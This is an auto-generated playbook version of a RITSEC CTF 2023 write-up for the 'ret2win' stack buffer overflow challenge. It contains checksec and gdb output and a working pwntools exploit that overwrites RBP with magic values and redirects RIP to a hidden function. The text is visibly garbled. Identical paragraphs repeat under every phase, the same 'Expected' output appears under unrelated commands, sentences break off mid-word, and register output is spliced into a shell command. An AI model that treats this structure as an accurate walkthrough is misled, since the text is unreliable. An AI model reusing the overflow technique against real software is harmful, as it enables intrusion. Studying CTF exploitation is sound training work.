# ret2win

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1E3E81BDCA67EB23`
> Repository: siunam321/CTF-Writeups
> Original path: RITSEC-CTF-2023/BIN-PWN/ret2win/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/RITSEC-CTF-2023/BIN-PWN/ret2win/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** RITSEC CTF 2023
**Difficulty:** 

## Description

83 Points / 208 Solves Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Concept

83 Points / 208 Solves Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Objective

Reproduce the documented solution for ret2win and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

netcat, python, pwntools, gdb, checksec, file

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: It's an 64-bit ELF executable, and it's not stripped. Let's view memory protections via pwntool's checksec: As you can see, it has no memory protections, like Stack, NX, PIE! We can try to run that executable and see what will happened: We can input something and it outputs our input. Now, let's use gdb to reverse engineer it! Note: I'm using gdb's plugin gef. Disassembling function main(): When main() function is ran, it'll call function user_input().

```bash
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:21:07(HKT)]
└> file ret2win
ret2win: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=6407290ddc178ebcff6a243a585c21e8c32a440b, for GNU/Linux 3.2.0, not stripped
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:21:08(HKT)]
└> chmod +x ret2win
```

**Expected:** ┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:24:19(HKT)]
└> checksec ret2win 
[*] '/home/siunam/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win/ret2win'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x400000)
    RWX:      Has RWX segments
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:25:35(HKT)]
└> ./ret2win
Are you expert at exploit development, join the world leading cybersecurity company, Republic of Potatoes(ROP)
[*] This is a simple pwn challenge...get to the secret function!!
test
[*] Good start test, now do some damage :)
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:25:37(HKT)]
└> gdb ./ret2win   
[...]
gef➤
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:28:53(HKT)]
└> python3 -c "print('A' * 32 + 'B' * 8)"
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB

┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:29:04(HKT)]
└> ./ret2win 
Are you expert at exploit development, join the world leading cybersecurity company, Republic of Potatoes(ROP)
[*] This is a simple pwn challenge

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: It's an 64-bit ELF executable, and it's not stripped. Let's view memory protections via pwntool's checksec: As you can see, it has no memory protections, like Stack, NX, PIE! We can try to run that executable and see what will happened: We can input something and it outputs our input. Now, let's use gdb to reverse engineer it! Note: I'm using gdb's plugin gef. Disassembling function main(): When main() function is ran, it'll call function user_input().

```bash
gef➤  disassemble main
Dump of assembler code for function main:
   0x000000000040121c :	endbr64
   0x0000000000401220 :	push   rbp
   0x0000000000401221 :	mov    rbp,rsp
   0x0000000000401224 :	lea    rdi,[rip+0xe85]        # 0x4020b0
   0x000000000040122b :	call   0x401070 
   0x0000000000401230 :	lea    rdi,[rip+0xee9]        # 0x402120
   0x0000000000401237 :	call   0x401070 
   0x000000000040123c :	mov    eax,0x0
   0x0000000000401241 :	call   0x4011e4 
   0x0000000000401246 :	mov    eax,0x0
   0x000000000040124b :	pop    rbp
   0x000000000040124c :	ret
End of assembler dump.
```

**Expected:** ┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:24:19(HKT)]
└> checksec ret2win 
[*] '/home/siunam/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win/ret2win'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x400000)
    RWX:      Has RWX segments
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:25:35(HKT)]
└> ./ret2win
Are you expert at exploit development, join the world leading cybersecurity company, Republic of Potatoes(ROP)
[*] This is a simple pwn challenge...get to the secret function!!
test
[*] Good start test, now do some damage :)
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:25:37(HKT)]
└> gdb ./ret2win   
[...]
gef➤
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:28:53(HKT)]
└> python3 -c "print('A' * 32 + 'B' * 8)"
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB

┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:29:04(HKT)]
└> ./ret2win 
Are you expert at exploit development, join the world leading cybersecurity company, Republic of Potatoes(ROP)
[*] This is a simple pwn challenge

### enumeration: Enumeration (command 3)

In this challenge, we can download a file: It's an 64-bit ELF executable, and it's not stripped. Let's view memory protections via pwntool's checksec: As you can see, it has no memory protections, like Stack, NX, PIE! We can try to run that executable and see what will happened: We can input something and it outputs our input. Now, let's use gdb to reverse engineer it! Note: I'm using gdb's plugin gef. Disassembling function main(): When main() function is ran, it'll call function user_input().

```bash
gef➤  disassemble user_input
Dump of assembler code for function user_input:
   0x00000000004011e4 :	endbr64
   0x00000000004011e8 :	push   rbp
   0x00000000004011e9 :	mov    rbp,rsp
   0x00000000004011ec :	sub    rsp,0x20
   0x00000000004011f0 :	lea    rax,[rbp-0x20]
   0x00000000004011f4 :	mov    rdi,rax
   0x00000000004011f7 :	mov    eax,0x0
   0x00000000004011fc :	call   0x4010a0 
   0x0000000000401201 :	lea    rax,[rbp-0x20]
   0x0000000000401205 :	mov    rsi,rax
   0x0000000000401208 :	lea    rdi,[rip+0xe71]        # 0x402080
   0x000000000040120f :	mov    eax,0x0
   0x0000000000401214 :	call   0x401090 
   0x0000000000401219 :	nop
   0x000000000040121a :	leave
   0x000000000040121b :	ret
End of assembler dump.
```

**Expected:** ┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:24:19(HKT)]
└> checksec ret2win 
[*] '/home/siunam/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win/ret2win'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x400000)
    RWX:      Has RWX segments
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:25:35(HKT)]
└> ./ret2win
Are you expert at exploit development, join the world leading cybersecurity company, Republic of Potatoes(ROP)
[*] This is a simple pwn challenge...get to the secret function!!
test
[*] Good start test, now do some damage :)
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:25:37(HKT)]
└> gdb ./ret2win   
[...]
gef➤
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:28:53(HKT)]
└> python3 -c "print('A' * 32 + 'B' * 8)"
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB

┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win)-[2023.04.01|20:29:04(HKT)]
└> ./ret2win 
Are you expert at exploit development, join the world leading cybersecurity company, Republic of Potatoes(ROP)
[*] This is a simple pwn challenge

### exploitation: Exploitation

Armed with above information, we can start to exploit stack buffer overflow vulnerability! Goal: Control the RIP register so that we can invoke function supersecrettoplevelfunction() Now, we can use gdb to confirm we can overflow the RBP register: As you can see, our RBP register is filled with 8 B's (42 in hex). The reason the RIP was not overflowed (technically it was, as we saw in the above screenshot, but there's more to it), is because the AAAAAAAA (0x4141414141414141) is considered a non-c

```bash
gef➤  p supersecrettoplevelfunction
$1 = {} 0x401196
```

**Expected:** gef➤  r
[...]
Are you expert at exploit development, join the world leading cybersecurity company, Republic of Potatoes(ROP)
[*] This is a simple pwn challenge...get to the secret function!!
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB
[*] Good start AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB, now do some damage :) 

Program received signal SIGSEGV, Segmentation fault.
0x0000000000401200 in user_input ()

[ Legend: Modified register | Code | Heap | Stack | String ]
──────────────────────────────────────────────────────────────────────────────────────────── registers ────
$rax   : 0x50              
$rbx   : 0x007fffffffdd68  →  0x007fffffffe0ef  →  "/home/siunam/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win/r[...]"
$rcx   : 0x0               
$rdx   : 0x0               
$rsp   : 0x007fffffffdc50  →  0x0000000000000001
$rbp   : 0x4242424242424242 ("BBBBBBBB"?)
$rsi   : 0x000000004052a0  →  "[*] Good start AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBB[...]"
$rdi   : 0x007fffffffd6c0  →  0x007ffff7e14e70  →   python3 -c "print('A' * 32 + 'B' * 8 + 'C' * 6)"  
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBCCCCCC

gef➤  r
[.

### exploitation: Exploitation (command 2)

Armed with above information, we can start to exploit stack buffer overflow vulnerability! Goal: Control the RIP register so that we can invoke function supersecrettoplevelfunction() Now, we can use gdb to confirm we can overflow the RBP register: As you can see, our RBP register is filled with 8 B's (42 in hex). The reason the RIP was not overflowed (technically it was, as we saw in the above screenshot, but there's more to it), is because the AAAAAAAA (0x4141414141414141) is considered a non-c

```py
#!/usr/bin/env python3
from pwn import *

def main():
    elf = ELF('./ret2win')
    # Local
    r = process(elf.path)
    # Remote
    # r = remote('ret2win.challenges.ctf.ritsec.club', 1337)

    padding = b'A' * 32

    # 0xcafebabe, 0xc0debabe RBP register in CMP instruction in function `supersecrettoplevelfunction()`
    # cmp1 = p64(0xcafebabe)
    # cmp2 = p64(0xc0debabe)
    cmp1 = b'\xbe\xba\xfe\xca'
    cmp2 = b'\xbe\xba\xde\xc0'

    supersecrettoplevelfunction = p64(elf.symbols.supersecrettoplevelfunction)

    # Stack: padding -> RBP: cmp1 + cmp2 -> RIP: supersecrettoplevelfunction()
    payload = padding + cmp1 + cmp2 + supersecrettoplevelfunction
    log.info(f'Payload: {payload}')

    # For GDB debug
    with open('payload', 'wb') as file:
        file.write(payload)

    # r.sendline(payload)
    r.sendlineafter(b'!!\n', payload)
    print(r.recvall())
    r.interactive()

if __name__ == '__main__':
    main()
```

**Expected:** gef➤  r
[...]
Are you expert at exploit development, join the world leading cybersecurity company, Republic of Potatoes(ROP)
[*] This is a simple pwn challenge...get to the secret function!!
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB
[*] Good start AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB, now do some damage :) 

Program received signal SIGSEGV, Segmentation fault.
0x0000000000401200 in user_input ()

[ Legend: Modified register | Code | Heap | Stack | String ]
──────────────────────────────────────────────────────────────────────────────────────────── registers ────
$rax   : 0x50              
$rbx   : 0x007fffffffdd68  →  0x007fffffffe0ef  →  "/home/siunam/ctf/RITSEC-CTF-2023/BIN-PWN/ret2win/r[...]"
$rcx   : 0x0               
$rdx   : 0x0               
$rsp   : 0x007fffffffdc50  →  0x0000000000000001
$rbp   : 0x4242424242424242 ("BBBBBBBB"?)
$rsi   : 0x000000004052a0  →  "[*] Good start AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBB[...]"
$rdi   : 0x007fffffffd6c0  →  0x007ffff7e14e70  →   python3 -c "print('A' * 32 + 'B' * 8 + 'C' * 6)"  
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBCCCCCC

gef➤  r
[.

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `RITSEC-CTF-2023/BIN-PWN/ret2win/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/RITSEC-CTF-2023/BIN-PWN/ret2win/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
